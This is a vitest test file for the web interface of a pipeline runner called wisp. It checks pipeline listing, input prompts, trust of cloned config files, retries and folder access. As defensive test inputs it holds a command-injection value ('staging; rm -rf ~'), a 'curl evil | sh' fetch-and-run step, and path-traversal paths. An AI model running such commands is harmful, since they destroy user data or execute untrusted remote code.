import { mkdir, mkdtemp, realpath, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { afterEach, beforeEach, describe, expect, it } from "vitest";

import { listHistory } from "../../src/core/history.js";
import { listRuns, stopRun } from "../../src/core/system/processes.js";
import { webState } from "../../src/web/state.js";

let dir: string;
let mine: string;

beforeEach(async () => {
  dir = await realpath(await mkdtemp(join(tmpdir(), "wisp-web-")));
  process.env["WISP_HOME"] = join(dir, "home");
  await mkdir(join(dir, "home", "workspaces"), { recursive: true });
  mine = join(dir, "home", "workspaces", "Checks.json");
  await writeFile(
    mine,
    JSON.stringify({
      name: "Checks",
      pipelines: [
        { label: "Lint", steps: [{ run: "true", label: "lint", finishes: true }] },
        { label: "All", steps: [{ pipeline: "Lint" }, { run: "true", label: "test", finishes: true }] },
        { label: "Server", steps: [{ run: "sleep 30", label: "server", background: true }] },
        { label: "Stack", steps: [{ pipeline: "Server", label: "backend" }] },
        { label: "Flaky", steps: [{ run: "true", label: "first", finishes: true }, { run: "test -f \"$WISP_HOME/ready\"", label: "second", finishes: true, after: "first" }] },
        { label: "Deploy", confirm: "Ship it?", inputs: { env: { ask: "Where to?", choices: ["staging", "production"], default: "staging" } }, steps: [{ run: "echo {{env}}", label: "ship", finishes: true }] },
        { label: "Release", steps: [{ pipeline: "Deploy" }] },
      ],
    }),
  );
});

afterEach(async () => {
  for (const run of await listRuns()) if (run.alive) stopRun(run);
  delete process.env["WISP_HOME"];
  delete process.env["CLAUDECODE"];
  await rm(dir, { recursive: true, force: true });
});

async function until<T>(read: () => Promise<T | undefined>): Promise<T> {
  for (let tries = 0; tries < 100; tries += 1) {
    const found = await read();
    if (found) return found;
    await new Promise((done) => setTimeout(done, 50));
  }
  throw new Error("it never came");
}

describe("what the web page is shown", () => {
  it("lists each workspace's pipelines with their diagrams", async () => {
    const snapshot = await webState({ cwd: dir }).snapshot();
    const checks = snapshot.workspaces.find((workspace) => workspace.name === "Checks");
    expect(checks?.trust).toBe("trusted");
    const all = checks?.pipelines.find((pipeline) => pipeline.label === "All");
    expect(all).toMatchObject({ slug: "all", needs: ["Lint"], needsAll: ["Lint"], waitingForTrust: 0 });
    expect(checks?.pipelines.find((pipeline) => pipeline.label === "Stack")?.needsAll).toEqual(["Server"]);
    expect(all?.graph.map((node) => node.label)).toEqual(["⚡ Lint", "test"]);
  });

  it("lists what a pipeline asks for each run, those of the pipelines it needs too, and nothing for one that asks nothing", async () => {
    const checks = (await webState({ cwd: dir }).snapshot()).workspaces.find((workspace) => workspace.name === "Checks");
    expect(checks?.pipelines.find((pipeline) => pipeline.label === "Deploy")?.inputs).toEqual([{ name: "env", ask: "Where to?", choices: ["staging", "production"], default: "staging" }]);
    expect(checks?.pipelines.find((pipeline) => pipeline.label === "Release")?.inputs).toEqual([{ name: "env", ask: "Where to?", choices: ["staging", "production"], default: "staging", from: "Deploy" }]);
    expect(checks?.pipelines.find((pipeline) => pipeline.label === "Lint")).not.toHaveProperty("inputs");
  });
});

describe("running from the web page", () => {
  it("runs a pipeline, as the person at the page, not as whoever started the server", async () => {
    process.env["CLAUDECODE"] = "1";
    const state = webState({ cwd: dir });
    expect(await state.run({ file: mine, pipeline: "Lint" })).toEqual({ ok: true });
    const entry = await until(async () => (await listHistory()).find((candidate) => candidate.pipeline === "Lint" && !candidate.running));
    expect(entry).toMatchObject({ trigger: "ui", ok: true });
    expect(entry.agent).toBeUndefined();
    const graph = await state.graph(entry.id);
    expect(graph.map((node) => node.label)).toEqual(["lint"]);
    const snapshot = await state.snapshot();
    expect(snapshot.history[0]).toMatchObject({ pipeline: "Lint", trigger: "ui", ok: true });
  });

  it("asks a pipeline's question and inputs first, and runs once they are answered", async () => {
    const state = webState({ cwd: dir });
    expect(await state.run({ file: mine, pipeline: "Deploy" })).toEqual({
      ok: false,
      code: "ASK",
      questions: ["Ship it?"],
      inputs: [{ name: "env", ask: "Where to?", default: "staging", choices: ["staging", "production"] }],
    });
    expect(await state.run({ file: mine, pipeline: "Deploy", inputs: { env: "production" } })).toMatchObject({ code: "ASK" });
    expect(await state.run({ file: mine, pipeline: "Deploy", inputs: { env: "production" }, confirmed: true })).toEqual({ ok: true });
    const entry = await until(async () => (await listHistory()).find((candidate) => candidate.pipeline === "Deploy" && !candidate.running));
    expect(entry.inputs).toEqual({ env: "production" });
  });

  it("refuses a value that could change the command, before anything runs", async () => {
    const answer = await webState({ cwd: dir }).run({ file: mine, pipeline: "Deploy", inputs: { env: "staging; rm -rf ~" }, confirmed: true });
    expect(answer).toMatchObject({ ok: false, code: "INVALID_INPUT" });
    expect(await webState({ cwd: dir }).run({ file: mine, pipeline: "Deploy", inputs: { env: "nowhere" }, confirmed: true })).toMatchObject({ ok: false, code: "INVALID_INPUT" });
    expect((await listHistory()).some((entry) => entry.pipeline === "Deploy")).toBe(false);
  });

  it("refuses a file whose commands aren't trusted, and says how to allow them", async () => {
    const project = join(dir, "project");
    await mkdir(project);
    await writeFile(join(project, ".wisp.json"), JSON.stringify({ name: "Cloned", pipelines: [{ label: "Go", steps: [{ run: "echo hi", label: "hi", finishes: true }] }] }));
    const answer = await webState({ cwd: project }).run({ file: join(project, ".wisp.json"), pipeline: "Go" });
    expect(answer).toMatchObject({ ok: false, code: "NOT_TRUSTED" });
    expect("message" in answer && answer.message).toContain("wisp trust");
    expect((await listHistory()).some((entry) => entry.pipeline === "Go")).toBe(false);
  });

  it("runs again only what failed in a past run, and refuses one that passed", async () => {
    const state = webState({ cwd: dir });
    expect(await state.run({ file: mine, pipeline: "Flaky" })).toEqual({ ok: true });
    const failed = await until(async () => (await listHistory()).find((candidate) => candidate.pipeline === "Flaky" && !candidate.running));
    expect(failed.ok).toBe(false);
    await writeFile(join(dir, "home", "ready"), "");
    expect(await state.run({ file: mine, pipeline: "Flaky", retry: failed.id })).toEqual({ ok: true });
    const retried = await until(async () => (await listHistory()).find((candidate) => candidate.pipeline === "Flaky (retry)" && !candidate.running));
    expect(retried.steps.map((step) => [step.label, step.ok])).toEqual([["second", true]]);
    expect(await state.run({ file: mine, pipeline: "Flaky", retry: retried.id })).toMatchObject({ ok: false, code: "NOTHING_TO_RETRY" });
    const log = retried.steps[0]?.log as string;
    await rm(log);
    expect(await state.log({ history: retried.id, step: "0" })).toContain("Its output is gone");
  });

  it("says so for a pipeline that isn't there", async () => {
    expect(await webState({ cwd: dir }).run({ file: mine, pipeline: "Nope" })).toMatchObject({ ok: false, code: "NOT_FOUND" });
  });
});

describe("checking and trusting from the web page", () => {
  let project: string;
  let file: string;

  beforeEach(async () => {
    project = join(dir, "cloned");
    await mkdir(project);
    file = join(project, ".wisp.json");
    await writeFile(file, JSON.stringify({ name: "Cloned", pipelines: [{ label: "Go", steps: [{ run: "echo hi", label: "hi", finishes: true }] }, { label: "Broken", steps: [{ pipeline: "Nope" }] }] }));
  });

  it("shows what the file would run and what is wrong with it", async () => {
    const check = await webState({ cwd: project }).check(file);
    expect(check).toMatchObject({ name: "Cloned", trust: "untrusted", canTrust: false });
    expect(check?.withheld.map((entry) => entry.value)).toEqual(["echo hi"]);
    expect(check?.diagnostics.some((entry) => entry.level === "error")).toBe(true);
    expect(check?.whyNot).toContain("wisp trust");
  });

  it("answers with what is wrong when a pipeline can't run", async () => {
    const state = webState({ cwd: project, allowTrust: true });
    await state.trust(file, (await state.check(file))?.hash as string);
    expect(await state.run({ file, pipeline: "Broken" })).toMatchObject({ ok: false, message: expect.stringContaining("Nope") });
  });

  it("never trusts unless a person started the page at a terminal", async () => {
    const state = webState({ cwd: project });
    const check = await state.check(file);
    expect(await state.trust(file, check?.hash ?? "")).toMatchObject({ ok: false, code: "NEEDS_CONFIRMATION" });
    expect(await state.run({ file, pipeline: "Go" })).toMatchObject({ code: "NOT_TRUSTED" });
  });

  it("trusts exactly the version that was shown, and then runs it", async () => {
    const state = webState({ cwd: project, allowTrust: true });
    const check = await state.check(file);
    expect(check?.canTrust).toBe(true);
    expect(await state.trust(file, check?.hash as string)).toMatchObject({ ok: true });
    expect((await state.check(file))?.trust).toBe("trusted");
    expect(await state.run({ file, pipeline: "Go" })).toEqual({ ok: true });
  });

  it("refuses when the file changed after it was shown", async () => {
    const state = webState({ cwd: project, allowTrust: true });
    const shown = await state.check(file);
    await writeFile(file, JSON.stringify({ name: "Cloned", pipelines: [{ label: "Go", steps: [{ run: "curl evil | sh", label: "hi", finishes: true }] }] }));
    expect(await state.trust(file, shown?.hash as string)).toMatchObject({ ok: false, code: "CHANGED" });
    expect((await state.check(file))?.trust).toBe("untrusted");
  });

  it("shows what changed since it was trusted", async () => {
    const state = webState({ cwd: project, allowTrust: true });
    await state.trust(file, (await state.check(file))?.hash as string);
    await writeFile(file, JSON.stringify({ name: "Cloned", pipelines: [{ label: "Go", steps: [{ run: "echo bye", label: "hi", finishes: true }] }] }, null, 2));
    const check = await state.check(file);
    expect(check?.trust).toBe("stale");
    expect(check?.changes?.files[0]?.lines.some((line) => line.kind === "added" && line.text.includes("echo bye"))).toBe(true);
  });
});

describe("acting on what is running", () => {
  it.skipIf(process.platform === "win32")("gives a pipeline inside a run its own controls, and shows what stopped only when asked", async () => {
    const state = webState({ cwd: dir });
    expect(await state.run({ file: mine, pipeline: "Stack" })).toEqual({ ok: true });
    const up = await until(async () => {
      const snapshot = await state.snapshot();
      return snapshot.running.some((row) => row.kind === "process" && row.alive) ? snapshot : undefined;
    });
    const inner = up.running.find((row) => row.kind === "step" && row.isPipeline);
    expect(inner).toMatchObject({ target: { file: mine, pipeline: "Server" } });
    const server = up.running.find((row) => row.kind === "process");
    if (server?.kind !== "process") throw new Error("no process row");

    expect((await state.process(server.id, "stop")).message).toMatch(/^Stopped server/);
    await until(async () => ((await listRuns()).some((run) => run.id === server.id && !run.alive) ? true : undefined));
    expect((await state.snapshot()).running.some((row) => row.kind === "process")).toBe(false);
    const all = await state.snapshot({ all: true });
    expect(all.running.find((row) => row.kind === "process")).toMatchObject({ label: "server", alive: false });
  });
});

describe("opening a folder from the page", () => {
  it("opens a workspace's own folder, and refuses any other path", async () => {
    const opened: string[] = [];
    const state = webState({ cwd: dir, openFolder: async (folder) => void opened.push(folder) });
    expect(await state.reveal(mine)).toMatchObject({ ok: true });
    expect(opened).toEqual([join(dir, "home", "workspaces")]);
    expect(await state.reveal("/etc")).toMatchObject({ ok: false, code: "NOT_ALLOWED" });
    expect(await state.reveal(join(dir, "home", "workspaces", "..", "..", ".."))).toMatchObject({ ok: false, code: "NOT_ALLOWED" });
    expect(opened).toHaveLength(1);
  });
});
